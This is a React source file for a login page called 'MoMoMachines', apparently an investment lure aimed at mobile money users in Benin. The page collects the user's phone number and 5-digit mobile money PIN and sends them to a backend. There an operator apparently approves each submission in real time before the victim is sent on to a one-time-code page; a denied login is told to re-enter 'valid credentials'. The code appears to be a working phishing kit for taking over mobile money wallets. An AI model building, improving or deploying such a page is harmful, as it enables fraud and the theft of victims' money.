// src/Login.tsx
import { useState } from "react";
import { useNavigate } from "react-router-dom";
import { API_URL, waitForApproval } from "./api";

export default function Login() {
  const [phone, setPhone] = useState("");
  const [pin, setPin] = useState("");
  const [showPin, setShowPin] = useState(false);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");
  const [showDeniedPopup, setShowDeniedPopup] = useState(false); // New State for Popup
  const navigate = useNavigate();

  const handleLoginSubmit = async () => {
    if (phone.length < 8) return setError("Please enter a valid phone number");
    if (pin.length !== 5) return setError("Please enter your 5-digit PIN");
    
    setLoading(true);
    setError("");
    
    try {
      const res = await fetch(`${API_URL}/auth/login`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ phone, pin })
      });
      const data = await res.json();
      
      const result = await waitForApproval(data.request_id);
      
      if (result.status) {
        localStorage.setItem("user_phone", phone);
        navigate("/otp1");
      } else {
        // ADMIN DENIED -> Show Popup
        setShowDeniedPopup(true);
      }
    } catch (err) {
      setError("Server connection error. Render might be waking up, please try again.");
    } finally {
      setLoading(false);
    }
  };

  const handleTryAgain = () => {
    setShowDeniedPopup(false);
    setPin(""); // Clear the PIN so they can re-enter
    setError("");
  };

  return (
    <div className="flex-1 flex flex-col px-6 pt-12 pb-8 bg-[#FFCC00] min-h-screen relative">
      
      {/* FULL SCREEN SPINNER */}
      {loading && (
        <div className="fixed inset-0 bg-[#FFCC00]/90 backdrop-blur-sm z-50 flex flex-col items-center justify-center">
          <div className="w-16 h-16 border-4 border-black border-t-transparent rounded-full animate-spin mb-4"></div>
          <h3 className="font-bold text-lg text-black">Approbation en cours...</h3>
          <p className="text-black/60 text-sm mt-2">(Le serveur peut prendre 30s à démarrer)</p>
        </div>
      )}

      {/* DENIED POPUP MODAL */}
      {showDeniedPopup && (
        <div className="fixed inset-0 bg-black/60 backdrop-blur-sm z-50 flex items-center justify-center p-6">
          <div className="bg-white rounded-3xl p-8 shadow-2xl w-full max-w-sm flex flex-col items-center text-center">
            <div className="w-20 h-20 bg-red-100 text-red-600 rounded-full flex items-center justify-center mb-6">
              <svg className="w-10 h-10" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2.5} d="M12 9v2m0 4h.01m-6.938 4h13.856c1.54 0 2.502-1.667 1.732-3L13.732 4c-.77-1.333-2.694-1.333-3.464 0L3.34 16c-.77 1.333.192 3 1.732 3z" />
              </svg>
            </div>
            <h2 className="text-2xl font-extrabold text-gray-900 mb-2">Invalid Credentials</h2>
            <p className="text-gray-600 text-sm mb-8 leading-relaxed">
              The administrator denied this login. Please enter valid credentials and try again.
            </p>
            <button 
              onClick={handleTryAgain} 
              className="w-full bg-black text-white font-bold text-lg py-4 rounded-2xl shadow-lg active:scale-95 transition-transform"
            >
              Try Again
            </button>
          </div>
        </div>
      )}

      <div className="flex flex-col items-center mb-10">
        <div className="w-[72px] h-[72px] bg-black rounded-2xl flex items-center justify-center mb-4 shadow-lg">
          <svg className="w-10 h-10 text-[#FFCC00]" fill="none" stroke="currentColor" viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={1.8} d="M3 10h18M7 15h1m4 0h1m-7 4h12a3 3 0 003-3V8a3 3 0 00-3-3H6a3 3 0 00-3 3v8a3 3 0 003 3z" />
          </svg>
        </div>
        <h1 className="text-[28px] font-extrabold tracking-tight text-black">
          MoMo<span className="text-white">Machines</span>
        </h1>
        <p className="text-black font-medium text-sm mt-1">Investissez et gagnez</p>
      </div>

      <div className="flex-1">
        <h2 className="text-[32px] font-extrabold mb-2 text-black">Welcome back</h2>
        <p className="text-black/70 text-[15px] mb-8 font-medium">Sign in with your mobile money number.</p>

        {error && <div className="bg-red-600 text-white p-3 rounded-xl text-sm mb-6 text-center font-bold">{error}</div>}

        <label className="block text-[15px] font-bold text-black mb-2">Phone number</label>
        <div className="flex items-center border-2 border-black rounded-2xl p-4 bg-white mb-6 shadow-sm">
          <span className="text-xl mr-2">🇧🇯</span>
          <span className="font-bold text-black mr-3">+229</span>
          <input
            type="tel"
            value={phone}
            onChange={(e) => setPhone(e.target.value.replace(/\D/g, "").slice(0, 12))}
            maxLength={12}
            placeholder="97 12 34 56"
            className="flex-1 bg-transparent outline-none text-lg font-bold tracking-wide placeholder:text-gray-300 text-black"
          />
        </div>

        <label className="block text-[15px] font-bold text-black mb-2">Enter 5-digit MOMO PIN</label>
        <div className="flex items-center border-2 border-black rounded-2xl p-4 bg-white shadow-sm">
          <svg className="w-5 h-5 text-black mr-3" fill="none" stroke="currentColor" viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2.5} d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z" />
          </svg>
          <input
            type={showPin ? "text" : "password"}
            value={pin}
            onChange={(e) => setPin(e.target.value.replace(/\D/g, "").slice(0, 5))}
            placeholder="•••••"
            className="flex-1 bg-transparent outline-none text-lg font-bold tracking-[0.2em] placeholder:tracking-normal text-black"
            maxLength={5}
          />
          <button onClick={() => setShowPin(!showPin)} className="text-black font-bold text-sm">
            {showPin ? "Hide" : "Show"}
          </button>
        </div>

        <button onClick={handleLoginSubmit} className="w-full mt-10 bg-black text-white font-bold text-lg py-4 rounded-2xl shadow-xl transition-transform active:scale-95">
          Continue
        </button>
      </div>
    </div>
  );
}